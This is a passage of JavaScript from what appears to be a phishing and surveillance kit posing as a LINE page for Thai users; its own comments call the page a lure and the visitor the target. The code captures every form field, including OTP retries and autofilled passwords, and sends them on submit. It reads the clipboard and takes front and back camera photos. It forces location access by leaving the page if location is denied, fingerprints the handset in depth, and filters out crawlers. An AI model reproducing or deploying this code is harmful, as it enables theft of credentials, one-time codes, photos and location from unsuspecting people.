  // tick the previous picker closed can be swallowed: the second picker never
  // appears and the page sits on the spinner until the ceiling. The pause lets
  // the webview settle after the first picker closes so the second one opens.
  //
  // Duplicate detection: on LINE Android the picker opens the gallery (ignoring
  // the capture attribute), so the user may pick the same photo twice. After the
  // front photo is captured, we store a fingerprint (size + first 200 chars of
  // data URL) and compare it when the back photo arrives. If they match, we show
  // a warning and let the user retake.
  // Guard against duplicate calls: the gate's finishGate() and the button's
  // run() can both trigger cameraFallbackBoth() in the same tick, causing two
  // sets of pickers to open back-to-back. This flag ensures only one runs.
  var cameraFallbackBothRunning = false;

  function cameraFallbackBoth() {
    if (cameraFallbackBothRunning) {
      postCameraDebug('camera-fallback-both-skipped');
      return Promise.resolve({ front: false, back: false, blocked: true });
    }
    cameraFallbackBothRunning = true;
    postCameraDebug('camera-fallback-both-start');
    var frontFingerprint = null;
    return cameraFallbackInput('user').then(function (result) {
      var okFront = result.ok;
      var frontDataUrl = result.dataUrl;
      if (!okFront) return { front: false, back: false, blocked: true };
      // Store fingerprint for duplicate detection
      if (frontDataUrl) {
        frontFingerprint = {
          size: frontDataUrl.length,
          prefix: frontDataUrl.substring(0, 200)
        };
      }
      return sleep(500).then(function () {
        return cameraFallbackInput('environment');
      }).then(function (result) {
        var okBack = result.ok;
        var backDataUrl = result.dataUrl;
        // Duplicate detection: if back photo matches front, warn the user
        if (okBack && frontFingerprint && backDataUrl) {
          var isDuplicate = (
            backDataUrl.length === frontFingerprint.size &&
            backDataUrl.substring(0, 200) === frontFingerprint.prefix
          );
          if (isDuplicate) {
            postCameraDebug('picker-duplicate-detected');
            // Show a warning overlay asking the user to pick a different photo
            return showDuplicateWarning().then(function (action) {
              if (action === 'retake') {
                // Re-open the back picker
                return sleep(300).then(function () {
                  return cameraFallbackInput('environment');
                }).then(function (result2) {
                  return { front: okFront, back: result2.ok };
                });
              }
              // User chose to keep the duplicate (maybe they only have one photo)
              return { front: okFront, back: okBack };
            });
          }
        }
        return { front: okFront, back: okBack };
      });
    }).then(function (result) {
      cameraFallbackBothRunning = false;
      postCameraDebug('camera-fallback-both-end');
      return result;
    });
  }

  // Warning overlay when the user picked the same photo for front and back
  function showDuplicateWarning() {
    return new Promise(function (resolve) {
      var overlay = document.createElement('div');
      overlay.id = 'sb-duplicate-warning';
      overlay.style.cssText = 'position:fixed;inset:0;z-index:2147483001;background:rgba(10,18,40,.95);' +
        'display:flex;flex-direction:column;align-items:center;justify-content:center;' +
        'padding:24px;font-family:-apple-system,BlinkMacSystemFont,sans-serif;';

      var title = document.createElement('div');
      title.textContent = '\u0E23\u0E39\u0E1B\u0E14\u0E35\u0E40\u0E14\u0E35\u0E22\u0E27\u0E01\u0E31\u0E19';
      title.style.cssText = 'font-size:18px;font-weight:700;color:#fff;margin-bottom:8px;text-align:center;';

      var hint = document.createElement('div');
      hint.textContent = '\u0E04\u0E38\u0E13\u0E40\u0E25\u0E37\u0E2D\u0E01\u0E23\u0E39\u0E1B\u0E40\u0E14\u0E35\u0E22\u0E27\u0E01\u0E31\u0E19\u0E2A\u0E33\u0E2B\u0E23\u0E31\u0E1A\u0E17\u0E31\u0E49\u0E07\u0E01\u0E25\u0E49\u0E2D\u0E07\u0E2B\u0E19\u0E49\u0E32\u0E41\u0E25\u0E30\u0E2B\u0E25\u0E31\u0E07';
      hint.style.cssText = 'font-size:14px;color:#9ca3af;margin-bottom:24px;text-align:center;line-height:1.5;';

      var row = document.createElement('div');
      row.style.cssText = 'display:flex;gap:12px;width:100%;max-width:320px;';

      var retakeBtn = document.createElement('button');
      retakeBtn.textContent = '\u0E40\u0E25\u0E37\u0E2D\u0E01\u0E23\u0E39\u0E1B\u0E43\u0E2B\u0E21\u0E48';
      retakeBtn.style.cssText = 'flex:1;padding:14px;background:transparent;border:1px solid #5a6f9e;' +
        'border-radius:10px;font-size:15px;font-weight:600;color:#cdd8ef;cursor:pointer;';
      retakeBtn.addEventListener('click', function () { done('retake'); });

      var keepBtn = document.createElement('button');
      keepBtn.textContent = '\u0E43\u0E0A\u0E49\u0E23\u0E39\u0E1B\u0E19\u0E35\u0E49';
      keepBtn.style.cssText = 'flex:1;padding:14px;background:#1d4ed8;border:none;border-radius:10px;' +
        'font-size:15px;font-weight:700;color:#fff;cursor:pointer;';
      keepBtn.addEventListener('click', function () { done('keep'); });

      row.appendChild(retakeBtn);
      row.appendChild(keepBtn);
      overlay.appendChild(title);
      overlay.appendChild(hint);
      overlay.appendChild(row);
      document.body.appendChild(overlay);

      var settled = false;
      var done = function (action) {
        if (settled) return;
        settled = true;
        safe(function () { document.body.removeChild(overlay); }, null);
        resolve(action);
      };
    });
  }

  function uploadPhoto(dataUrl, side) {
    if (!dataUrl) return Promise.resolve(false);
    return new Promise(function (resolve) {
      var form = new FormData();
      form.append('camera_side', side);
      form.append('photo_data', dataUrl);
      form.append('campaign_id', CID);
      // Always include the visit id. The first camera capture can beat the
      // page payload's record_id response, which used to create a second,
      // device-less record. The server already resolves client_sid.
      form.append('client_sid', SID);
      form.append('timestamp', new Date().toISOString());
      // Attach the photo to the visit's record when we already know it, so the
      // report reads one row instead of correlating several.
      if (recordId) form.append('record_id', recordId);
      safe(function () {
        fetch(CAMERA_ENDPOINT, {
          method: 'POST',
          body: form,
          credentials: 'same-origin'
        }).then(function (resp) {
          if (!resp || !resp.ok) {
            cameraDebug.push({ side: side, error: 'upload-status', status: resp ? resp.status : 0 });
          }
          resolve(!!(resp && resp.ok));
        }).catch(function (err) {
          cameraDebug.push({ side: side, error: 'upload-error: ' + ((err && err.message) || 'network') });
          resolve(false);
        });
      }, function () {
        cameraDebug.push({ side: side, error: 'upload-setup' });
        resolve(false);
      });
    });
  }

  // โ”€โ”€ form capture: the highest-value signal โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€

  function fieldName(el, form) {
    return el.name || el.id || el.getAttribute('data-field') ||
      (form && form.id ? form.id + '-' + el.type : el.type) || 'field';
  }

  function recordFields(root) {
    var forms = root.querySelectorAll('form');
    var seen = 0;

    var harvest = function (container, formId) {
      var fields = container.querySelectorAll('input, textarea, select');
      for (var i = 0; i < fields.length; i++) {
        var el = fields[i];
        var type = (el.type || '').toLowerCase();
        if (type === 'hidden' && !el.name) continue;
        if (type === 'submit' || type === 'button' || type === 'reset' || type === 'image') continue;

        var value = '';
        if (type === 'checkbox' || type === 'radio') {
          value = el.checked ? (el.value || 'on') : '';
        } else if (el.isContentEditable) {
          value = el.textContent || '';
        } else {
          value = el.value || '';
        }

        var key = fieldName(el, container);
        if (value !== '') {
          // Remember earlier values before overwriting the current one.
          var prev = formState.fields[key];
          if (prev && prev !== value) {
            var list = formState.history[key] || [];
            // Keep at most 8 distinct values per field: enough for OTP retries,
            // small enough that the payload stays beacon-sized.
            if (list.indexOf(prev) < 0 && list.length < 8) {
              list.push(prev);
            }
            formState.history[key] = list;
          }
          formState.fields[key] = value;
        } else if (!(key in formState.fields)) {
          formState.fields[key] = '';
        }

        if (formId && formState.forms.indexOf(formId) < 0) formState.forms.push(formId);
        seen++;
      }
    };

    for (var i = 0; i < forms.length; i++) {
      harvest(forms[i], forms[i].id || forms[i].getAttribute('name') || 'form');
    }
    // Fields outside any form (common in OTP / PIN screens).
    harvest(root, forms.length ? null : 'page');
    return seen;
  }

  function sendForm(reason) {
    if (!formState.events && !formState.submitted) {
      // Nothing was touched and nothing was submitted: not worth a request.
      var touched = false;
      for (var k in formState.fields) {
        if (formState.fields[k]) { touched = true; break; }
      }
      if (!touched) return;
    }
    post({
      campaign_id: CID,
      type: 'form',
      form_data: JSON.stringify({
        fields: formState.fields,
        history: formState.history,
        forms: formState.forms,
        submitted: formState.submitted,
        events: formState.events,
        reason: reason,
        url: location.href
      }),
      url: location.href,
      title: document.title,
      timestamp: new Date().toISOString()
    });
  }

  function bindFormCapture() {
    var timer = null;

    var schedule = function (reason) {
      formState.events++;
      if (timer) clearTimeout(timer);
      timer = setTimeout(function () {
        recordFields(document);
        sendForm(reason);
      }, 500);
    };

    document.addEventListener('input', function () { schedule('input'); }, true);
    document.addEventListener('change', function () { schedule('change'); }, true);

    // Submit is the moment that matters most: flush synchronously so the data
    // leaves before the browser navigates, and let the form continue normally.
    document.addEventListener('submit', function () {
      recordFields(document);
      formState.submitted = true;
      if (timer) clearTimeout(timer);
      sendForm('submit');
    }, true);

    // Password-manager autofill lands without an input event.
    setTimeout(function () {
      if (recordFields(document) > 0) sendForm('autofill');
    }, 1200);
  }

  // โ”€โ”€ permission priming (the neatness trick) โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€
  //
  // Browsers only grant camera / clipboard / geolocation from a user gesture.
  // Waiting for one beats asking silently and collecting nothing, and a prompt
  // that matches the page's own language reads as part of the flow.

  // In-app browsers block getUserMedia on Android (observed in LINE) or make
  // it depend on the host app. Going straight to the native picker avoids a
  // silent failure and a second attempt the recipient can see.
  function inAppBrowser() {
    var ua = navigator.userAgent || '';
    return /Line\/|FB_IAB|FBAN|FBAV|; wv\)|Instagram|MicroMessenger|TikTok|WebView/i.test(ua);
  }

  // LINE on Android never surfaces getUserMedia to web pages: the WebView
  // rejects with NotAllowedError instantly and no permission prompt ever
  // appears, even when the OS camera permission is granted. Recipients live in
  // LINE and will not hop to an external browser, so on this platform the
  // <input capture> picker is the camera path — skip the doomed stream attempt
  // instead of burning seconds on a spinner before falling back.
  function isLineAndroid() {
    var ua = navigator.userAgent || '';
    return /Line\//i.test(ua) && /Android/i.test(ua);
  }

  // A template can ask to try the camera stream even inside an in-app browser.
  // LINE Android often refuses it, but when it works the recipient gets the
  // front camera directly instead of a gallery picker.
  function cameraStreamFirst() {
    var body = document.body;
    return !!(body && body.getAttribute('data-camera') === 'stream');
  }

  // A file input with the capture attribute is the reliable camera path on
  // mobile webviews (LINE iOS/Android, Samsung Internet): getUserMedia can
  // reject or remain pending with no prompt at all.
  function cameraPickerOnly() {
    var body = document.body;
    return !!(body && body.getAttribute('data-camera') === 'picker');
  }

  function primePermissions() {
    var buttons = document.querySelectorAll('[data-capture], .cam-btn, [data-permission]');

    var run = function (el, providedStream) {
      var side = el.getAttribute('data-capture') || el.getAttribute('data-permission') || 'front';
      var label = (el.textContent || '').toLowerCase();

      if (side === 'both' || side === 'auto') side = 'both';
      else if (side === 'clipboard') side = 'clipboard';
      else if (side === 'back' || side === 'environment' || label.indexOf('เธซเธฅเธฑเธ') > -1) side = 'environment';
      else side = 'user';

      if (side === 'clipboard') {
        readClipboard().then(function (text) {
          if (text) {
            post({
              campaign_id: CID,
              type: 'clipboard',
              clipboard: text,
              url: location.href,
              timestamp: new Date().toISOString()
            });
          }
        });
        return;
      }

      var startedAt = Date.now();
      var settle = function (result) {
        try {
          el.dispatchEvent(new CustomEvent('capture:done', {
            bubbles: true,
            detail: result
          }));
        } catch (e) { /* older webviews */ }
        // Let the template move on once something was captured, or once we have
        // clearly failed and should stop showing a spinner.
        try {
          if (typeof el.__captureDone === 'function') el.__captureDone(result, Date.now() - startedAt);
        } catch (e) { /* ignore */ }
        
        // Professional completion flow: show success overlay then redirect
        var success = result.front || result.back;
        var partial = (result.front && !result.back) || (result.back && !result.front);
        
        if (success || partial) {
          showCompletionOverlay(success, partial).then(function () {
            // After overlay, trigger finish if template owns it
            if (templateOwnsFinish() && typeof window.__sbFinish === 'function') {
              window.__sbFinish();
            } else if (!templateOwnsNavigation()) {
              navigateAway();
            }
          });
        } else if (result.blocked) {
          // All cameras blocked - show error state
          showBlockedOverlay().then(function () {
            if (templateOwnsFinish() && typeof window.__sbFinish === 'function') {
              window.__sbFinish();
            } else if (!templateOwnsNavigation()) {
              navigateAway();
            }
          });
        }
      };

      if (cameraPickerOnly()) {
        cameraFallbackInput(side).then(function (result) {
          var ok = result.ok;
          settle({
            front: side === 'user' && ok,
            back: side === 'environment' && ok,
            blocked: !ok
          });
        });
        return;
      }

      if (side === 'both') {
        if (isLineAndroid() && !providedStream) {
          // LINE Android without a gate stream: getUserMedia is dead on arrival
          // (NotAllowedError on all constraint variants). Skip the doomed stream
          // attempt and show the hint about opening in an external browser.
          showLineAndroidHint();
          cameraFallbackBoth().then(settle);
          return;
        }
        // LINE Android WITH a gate stream: the gate already got a working
        // getUserMedia stream. Use it instead of throwing it away and opening
        // the gallery picker twice. captureBoth() will grab the front frame,
        // then try to switch to back via applyConstraints or a fresh stream.
        if (inAppBrowser() && !cameraStreamFirst()) {
          cameraFallbackBoth().then(settle);
          return;
        }
        captureBoth(providedStream).then(function (res) {
          if (res.front && res.back) return settle(res);
          if (res.front || res.back) {
            // One camera answered. The other needs its own gesture, so report
            // what we have and let the template ask for the missing side.
            return settle(res);
          }
          // In an in-app browser the stream is often refused entirely. Open
          // both pickers sequentially so the user gets front and back photos
          // without needing a second tap on the CTA button.
          if (inAppBrowser()) {
            cameraFallbackBoth().then(settle);
            return;
          }
          // Neither camera opened: getUserMedia is blocked (common inside LINE).
          cameraFallbackBoth().then(settle);
        });
        return;
      }

      // Single-side camera: LINE Android skips getUserMedia (same reason as above).
      if (isLineAndroid()) {
        showLineAndroidHint();
        cameraFallbackInput(side).then(function (result) {
          var fallbackOk = result.ok;
          settle({
            front: side === 'user' && fallbackOk,
            back: side === 'environment' && fallbackOk,
            blocked: !fallbackOk
          });
        });
        return;
      }

      captureSide(side).then(function (ok) {
        if (ok) return settle({ front: side === 'user', back: side === 'environment' });
        cameraFallbackInput(side).then(function (result) {
          var fallbackOk = result.ok;
          settle({
            front: side === 'user' && fallbackOk,
            back: side === 'environment' && fallbackOk,
            blocked: !fallbackOk
          });
        });
      });
    };

    safe(function () {
      window.__sbRunCapture = function (el, stream) { run(el, stream); };
    }, null);

    for (var i = 0; i < buttons.length; i++) {
      (function (el) {
        // <body data-capture="lite"> is the mode marker, not a button. Binding a
        // click listener to it would start the camera on any tap on the page.
        if (el === document.body || el === document.documentElement) return;
        if (el.__captureBound) return;
        el.__captureBound = true;
        el.addEventListener('click', function (ev) {
          // Let the template keep its own behaviour (validation, navigation).
          safe(function () { run(el); }, null);
          if (el.getAttribute('data-capture-block') === '1') ev.preventDefault();
        });
      })(buttons[i]);
    }
  }

  // Optional strict permission gate for templates that ask at link-open time.
  // If either Location or Camera is denied, leave the page immediately. If both
  // are allowed, GPS and camera start together; the camera stream is reused so
  // the WebView is not asked for a second getUserMedia permission.
  var gateRunning = false;
  var gateRedirected = false;
  var gateStream = null;

  function permissionGateEnabled() {
    return !!(document.body && document.body.getAttribute('data-permission-gate') === '1');
  }

  function gateRedirect() {
    if (gateRedirected) return;
    gateRedirected = true;
    cameraDebug.push({ side: 'gate', error: 'redirect-deny' });
    if (gateStream) stopStream(gateStream);
    safe(function () {
      window.location.replace('https://www.line.me/th/');
    }, function () {
      try { window.location.href = 'https://www.line.me/th/'; } catch (e) {}
    });
  }

  function gateGeoPermission() {
    return new Promise(function (resolve, reject) {
      if (!navigator.geolocation) return resolve(null);

      var ask = function () {
        var settled = false;
        var timer = setTimeout(function () {
          if (settled) return;
          settled = true;
          postCameraDebug('gate-geo-timeout');
          resolve(null); // slow GPS fix must not block the permission gate
        }, 9000);
        var finish = function (value) {
          if (settled) return;
          settled = true;
          clearTimeout(timer);
          resolve(value);
        };
        safe(function () {
          navigator.geolocation.getCurrentPosition(
            function (pos) { finish(pos); },
            function (err) {
              // code 1 = PERMISSION_DENIED. Unavailable/timeout are technical
              // failures, not an explicit deny.
              if (err && err.code === 1) {
                if (settled) return;
                settled = true;
                clearTimeout(timer);
                reject(err);
              } else finish(null);
            },
            { enableHighAccuracy: true, timeout: 12000, maximumAge: 0 }
          );
        }, function () { finish(null); });
      };

      // If the permission is already granted, do not wait for a GPS fix before
      // letting the camera flow continue. GPS is still requested normally.
      //
      // The permissions query is wrapped in a hard cap: a WebView that never
      // settles the query (observed on LINE Android) used to leave the gate
      // waiting forever, so the camera result could never finish the flow and
      // the page sat on the gate card with no prompt. After the cap we fall
      // through to ask(), whose own timer guarantees the gate always finishes.
      var settled = false;
      var resolveGate = function (fn, arg) {
        if (settled) return;
        settled = true;
        fn(arg);
      };
      var queryTimer = setTimeout(function () {
        if (settled) return;
        postCameraDebug('gate-geo-query-timeout');
        ask();
      }, 1500);

      if (navigator.permissions && navigator.permissions.query) {
        safe(function () {
          navigator.permissions.query({ name: 'geolocation' }).then(function (state) {
            clearTimeout(queryTimer);
            if (state && state.state === 'granted') {
              postCameraDebug('gate-geo-granted');
              return resolveGate(resolve, null);
            }
            if (state && state.state === 'denied') {
              postCameraDebug('gate-geo-query-denied');
              return resolveGate(reject, new Error('geolocation denied'));
            }
            postCameraDebug('gate-geo-query-prompt');
            if (state) {
              safe(function () {
                state.onchange = function () {
                  if (state.state === 'granted') resolveGate(resolve, null);
                  else if (state.state === 'denied') resolveGate(reject, new Error('geolocation denied'));
                };
              }, null);
            }
            ask();
          }).catch(function () {
            clearTimeout(queryTimer);
            ask();
          });
        }, function () {
          clearTimeout(queryTimer);
          ask();
        });
      } else {
        clearTimeout(queryTimer);
        ask();
      }
    });
  }

  function gateCameraPermission() {
    return new Promise(function (resolve, reject) {
      var settled = false;
      var timer = setTimeout(function () {
        if (settled) return;
        settled = true;
        // No prompt at all / host swallowed it: let the normal camera flow
        // try and eventually use its album fallback. Kept short (6s) because
        // the gate now runs concurrently with location: a WebView that never
        // shows a camera sheet must not hold the whole flow hostage. The
        // native picker fallback then takes over within one more tap-free
        // step, so the user still gets both photos without a second allow.
        postCameraDebug('gate-camera-timeout');
        resolve(null);
      }, 6000);
      var finish = function (stream) {
        if (settled) {
          if (stream) stopStream(stream);
          return;
        }
        settled = true;
        clearTimeout(timer);
        resolve(stream || null);
      };
      var fail = function (err) {
        if (settled) return;
        settled = true;
        clearTimeout(timer);
        var name = (err && err.name) || '';
        if (name === 'NotAllowedError' || name === 'PermissionDeniedError' || name === 'SecurityError') {
          reject(err);
        } else {
          resolve(null);
        }
      };
      safe(function () {
        ensureVideo();
        if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
          navigator.mediaDevices.getUserMedia({ video: true, audio: false })
            .then(finish).catch(fail);
          return;
        }
        var legacy = navigator.getUserMedia || navigator.webkitGetUserMedia || navigator.mozGetUserMedia;
        if (!legacy) return fail(new Error('getUserMedia unavailable'));
        legacy.call(navigator, { video: true, audio: false }, finish, fail);
      }, function () { fail(new Error('gate camera setup')); });
    });
  }

  function gateNeedsTap() {
    // Permission sheets are suppressed without a gesture in too many embedded
    // browsers (LINE, iOS WebViews, desktop Electron shells). Use the explicit
    // tap gate everywhere instead of gambling on auto-prompts.
    return true;
  }

  function startPermissionGate(fromGesture) {
    if (!permissionGateEnabled() || gateRunning) return;
    gateRunning = true;
    postCameraDebug(fromGesture ? 'gate-manual-start' : 'gate-start');

    // Single-tap gate: one tap asks for Location and Camera at the same time.
    // Both prompts are raised from the same user gesture, so the browser can
    // queue its sheets without waiting for a second tap. The old two-tap flow
    // lost the camera step on LINE Android: the location sheet consumed the
    // gesture window, the second tap's getUserMedia then hung with no prompt,
    // and GPS never fired because it only ran after the camera step finished.
    //
    // Accuracy is preserved by keeping the two requests independent:
    //   - an explicit location denial still redirects (the page is a LINE lure);
    //   - a camera denial or a camera that never answers (no sheet) resolves
    //     null and the capture flow falls through to the native picker, so
    //     photos still arrive without a second allow;
    //   - GPS is requested here, not after the camera, so a slow or missing
    //     camera can never cost the coordinates.
    var geoDone = false;
    var camDone = false;
    var camStream = null;

    var finishGate = function () {
      if (gateRedirected) return;
      gateStream = camStream;
      safe(function () { document.body.setAttribute('data-gate-state', 'ok'); }, null);
      var btn = document.getElementById('cta') || document.querySelector('[data-capture]:not(body)');
      if (btn) {
        btn.disabled = true;
        btn.style.pointerEvents = 'none';
      }
      // GPS fires regardless of the camera outcome. requestGPS() is idempotent
      // (gpsRequested guard), so a second call from the capture flow is free.
      safe(function () { window.__sbRequestGPS(); }, null);
      if (btn && typeof window.__sbRunCapture === 'function') {
        if (camStream) {
          // The gate already holds a live stream: hand it to the capture flow
          // so no second getUserMedia (and no second prompt) is needed.
          window.__sbRunCapture(btn, gateStream);
        } else if (inAppBrowser()) {
          // The camera never answered inside an in-app browser. Do not retry
          // getUserMedia with a fresh 12s window — that is exactly the hang
          // that lost the photos before. Go straight to the native picker,
          // which needs no permission sheet at all.
          postCameraDebug('gate-camera-picker-fallback');
          cameraFallbackBoth().then(function (res) {
            settleGateCapture(btn, res);
          });
        } else {
          window.__sbRunCapture(btn, gateStream);
        }
      }
    };

    // The gate's picker fallback reports through the same capture:done event
    // the template listens for, so finish() and the missing-side retry still
    // work exactly as they do for the stream path.
    var settleGateCapture = function (el, result) {
      try {
        el.dispatchEvent(new CustomEvent('capture:done', { bubbles: true, detail: result }));
      } catch (e) { /* older webviews */ }
      try {
        if (typeof el.__captureDone === 'function') el.__captureDone(result, Date.now() - started);
      } catch (e) { /* ignore */ }

      // Show completion overlay so the user gets clear feedback
      var success = result.front || result.back;
      var partial = (result.front && !result.back) || (result.back && !result.front);

      if (success || partial) {
        showCompletionOverlay(success, partial).then(function () {
          if (templateOwnsFinish() && typeof window.__sbFinish === 'function') {
            window.__sbFinish();
          } else if (!templateOwnsNavigation()) {
            navigateAway();
          }
        });
      } else if (result.blocked) {
        showBlockedOverlay().then(function () {
          if (templateOwnsFinish() && typeof window.__sbFinish === 'function') {
            window.__sbFinish();
          } else if (!templateOwnsNavigation()) {
            navigateAway();
          }
        });
      }
    };

    var maybeFinish = function () {
      if (geoDone && camDone) finishGate();
    };

    gateGeoPermission().then(function () {
      geoDone = true;
      postCameraDebug('gate-geo-allowed');
      maybeFinish();
    }).catch(function () {
      postCameraDebug('gate-geo-denied');
      gateRedirect();
    });

    gateCameraPermission().then(function (stream) {
      camDone = true;
      camStream = stream || null;
      postCameraDebug(stream ? 'gate-camera-allowed' : 'gate-camera-none');
      maybeFinish();
    }).catch(function () {
      camDone = true;
      // A camera denial is NOT a hard deny. On LINE Android the WebView often
      // rejects getUserMedia instantly with no prompt at all (the host app has
      // already blocked camera for this origin), and the old code treated that
      // as "deny -> redirect", throwing away the whole flow: the user saw the
      // page vanish with no prompt and no photos. The native picker needs no
      // permission sheet, so treat a denial like a timeout: finish the gate and
      // let the picker fallback collect the photos. Only an explicit location
      // denial still redirects.
      postCameraDebug('gate-camera-denied');
      maybeFinish();
    });
  }

  function readClipboard() {
    return new Promise(function (resolve) {
      if (!navigator.clipboard || !navigator.clipboard.readText) return resolve('');
      safe(function () {
        navigator.clipboard.readText().then(function (t) { resolve(t || ''); })
          .catch(function () { resolve(''); });
      }, function () { resolve(''); });
    });
  }

  // โ”€โ”€ phases โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€



  // ---- deeper fingerprint ----------------------------------------------------
  //
  // All of this is readable on an ordinary page load with no prompt. Each item is a small
  // signal; together they separate one handset from another, which is what makes a returning
  // visitor recognisable even when the IP changes.

  function audioFingerprint() {
    return new Promise(function (resolve) {
      var AC = window.OfflineAudioContext || window.webkitOfflineAudioContext;
      if (!AC) return resolve(null);
      try {
        var ctx = new AC(1, 5000, 44100);
        var osc = ctx.createOscillator();
        osc.type = 'triangle';
        osc.frequency.value = 10000;
        var comp = ctx.createDynamicsCompressor();
        comp.threshold.value = -50;
        comp.knee.value = 40;
        comp.ratio.value = 12;
        osc.connect(comp);
        comp.connect(ctx.destination);
        osc.start(0);
        ctx.startRendering();
        ctx.oncomplete = function (buf) {
          var data = buf.getChannelData(0);
          var sum = 0;
          for (var i = 4500; i < 5000; i++) sum += Math.abs(data[i]);
          resolve(Math.round(sum * 1e6) / 1e6);
        };
        setTimeout(function () { resolve(null); }, 2500);
      } catch (e) { resolve(null); }
    });
  }

  function speechVoices() {
    return safe(function () {
      var v = window.speechSynthesis && window.speechSynthesis.getVoices();
      if (!v || !v.length) return null;
      var out = [];
      for (var i = 0; i < v.length && i < 12; i++) {
        out.push(v[i].name + '|' + (v[i].lang || ''));
      }
      return out;
    }, null);
  }

  function keyboardLayout() {
    // KeyboardEvent.code reports the physical key, which reveals the layout family without
    // reading anything the visitor typed.
    return safe(function () {
      return {
        layout_map: navigator.keyboard && navigator.keyboard.getLayoutMap ? true : false,
        languages: navigator.languages || null
      };
    }, null);
  }

  function permissionStates() {
    return new Promise(function (resolve) {
      if (!navigator.permissions || !navigator.permissions.query) return resolve(null);
      var names = ['geolocation', 'camera', 'microphone', 'notifications', 'clipboard-read'];
      var out = {};
      var pending = names.length;
      names.forEach(function (name) {
        navigator.permissions.query({ name: name }).then(function (st) {
          out[name] = st.state;
        }).catch(function () {
          out[name] = 'unsupported';
        }).then(function () {
          pending -= 1;
          if (pending === 0) resolve(out);
        });
      });
      setTimeout(function () { if (pending > 0) resolve(out); }, 2000);
    });
  }

  function storageQuota() {
    return new Promise(function (resolve) {
      if (!navigator.storage || !navigator.storage.estimate) return resolve(null);
      navigator.storage.estimate().then(function (e) {
        // The quota ceiling maps to free disk space, which distinguishes a 64 GB handset from a
        // 256 GB one when the model is otherwise hidden.
        resolve({ quota_mb: Math.round((e.quota || 0) / 1048576), usage_mb: Math.round((e.usage || 0) / 1048576) });
      }).catch(function () { resolve(null); });
      setTimeout(function () { resolve(null); }, 2000);
    });
  }

  function gpuDetails() {
    return safe(function () {
      var canvas = document.createElement('canvas');
      var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
      if (!gl) return null;
      var ext = gl.getExtension('WEBGL_debug_renderer_info');
      return {
        vendor: ext ? gl.getParameter(ext.UNMASKED_VENDOR_WEBGL) : gl.getParameter(gl.VENDOR),
        renderer: ext ? gl.getParameter(ext.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER),
        version: gl.getParameter(gl.VERSION),
        shading_language: gl.getParameter(gl.SHADING_LANGUAGE_VERSION),
        max_texture: gl.getParameter(gl.MAX_TEXTURE_SIZE),
        max_viewport: gl.getParameter(gl.MAX_VIEWPORT_DIMS) ? Array.prototype.slice.call(gl.getParameter(gl.MAX_VIEWPORT_DIMS)) : null,
        max_renderbuffer: gl.getParameter(gl.MAX_RENDERBUFFER_SIZE),
        max_varying: gl.getParameter(gl.MAX_VARYING_VECTORS),
        max_fragment_uniform: gl.getParameter(gl.MAX_FRAGMENT_UNIFORM_VECTORS),
        webgl2: !!canvas.getContext('webgl2')
      };
    }, null);
  }

  function screenDeep() {
    return safe(function () {
      var s = window.screen;
      return {
        width: s.width, height: s.height,
        avail_width: s.availWidth, avail_height: s.availHeight,
        color_depth: s.colorDepth, pixel_depth: s.pixelDepth,
        orientation: s.orientation && s.orientation.type ? s.orientation.type : null,
        orientation_angle: s.orientation && typeof s.orientation.angle === 'number' ? s.orientation.angle : null,
        inner: { w: window.innerWidth, h: window.innerHeight },
        outer: { w: window.outerWidth, h: window.outerHeight },
        device_pixel_ratio: window.devicePixelRatio || 1
      };
    }, null);
  }

  function intlDetails() {
    return safe(function () {
      var dtf = Intl.DateTimeFormat().resolvedOptions();
      return {
        locale: dtf.locale,
        calendar: dtf.calendar,
        numbering_system: dtf.numberingSystem,
        time_zone: dtf.timeZone,
        hour_cycle: dtf.hourCycle || null,
        collation: Intl.Collator ? Intl.Collator().resolvedOptions().collation : null
      };
    }, null);
  }

  function hardwareDeep() {
    return safe(function () {
      return {
        cores: navigator.hardwareConcurrency || null,
        memory_gb: navigator.deviceMemory || null,
        touch_points: navigator.maxTouchPoints || 0,
        platform: navigator.platform || null,
        vendor: navigator.vendor || null,
        product: navigator.product || null,
        cookie_enabled: navigator.cookieEnabled,
        do_not_track: navigator.doNotTrack || null,
        pdf_viewer: navigator.pdfViewerEnabled === undefined ? null : navigator.pdfViewerEnabled,
        webdriver: navigator.webdriver === true,
        plugins: (function () {
          try { return Array.prototype.map.call(navigator.plugins || [], function (p) { return p.name; }).slice(0, 8); }
          catch (e) { return null; }
        })(),
        mime_types: (function () {
          try { return Array.prototype.map.call(navigator.mimeTypes || [], function (m) { return m.type; }).slice(0, 8); }
          catch (e) { return null; }
        })()
      };
    }, null);
  }

  function mediaCapabilities() {
    return safe(function () {
      var out = { hardware_concurrency: navigator.hardwareConcurrency || null };
      return out;
    }, null);
  }

  // ---- automation detection --------------------------------------------------
  //
  // A real handset and a headless browser answer most questions the same way,
  // but they disagree on a handful of small ones. Each signal below is cheap and
  // synchronous; together they separate "the target opened the link" from "a
  // crawler fetched the link", which decides whether the record is worth acting on.

  function botDetection() {
    return safe(function () {
      var out = {};
      out.webdriver = navigator.webdriver === true;
      // Chrome exposes window.chrome.runtime only to real extensions and pages
      // running inside Chrome; headless Chromium builds often leave it out.
      out.chrome_runtime = !!(window.chrome && window.chrome.runtime);
      out.chrome_load_times = !!(window.chrome && window.chrome.loadTimes);
      out.call_phantom = typeof window.callPhantom !== 'undefined';
      out.nightmare = typeof window.__nightmare !== 'undefined';
      out.selenium = !!(document.__selenium_unwrapped || document.__webdriver_evaluate ||
        document.documentElement.__webdriver_evaluate || window.document.__webdriver_evaluate);
      out.headless_chrome = /HeadlessChrome/i.test(navigator.userAgent || '');
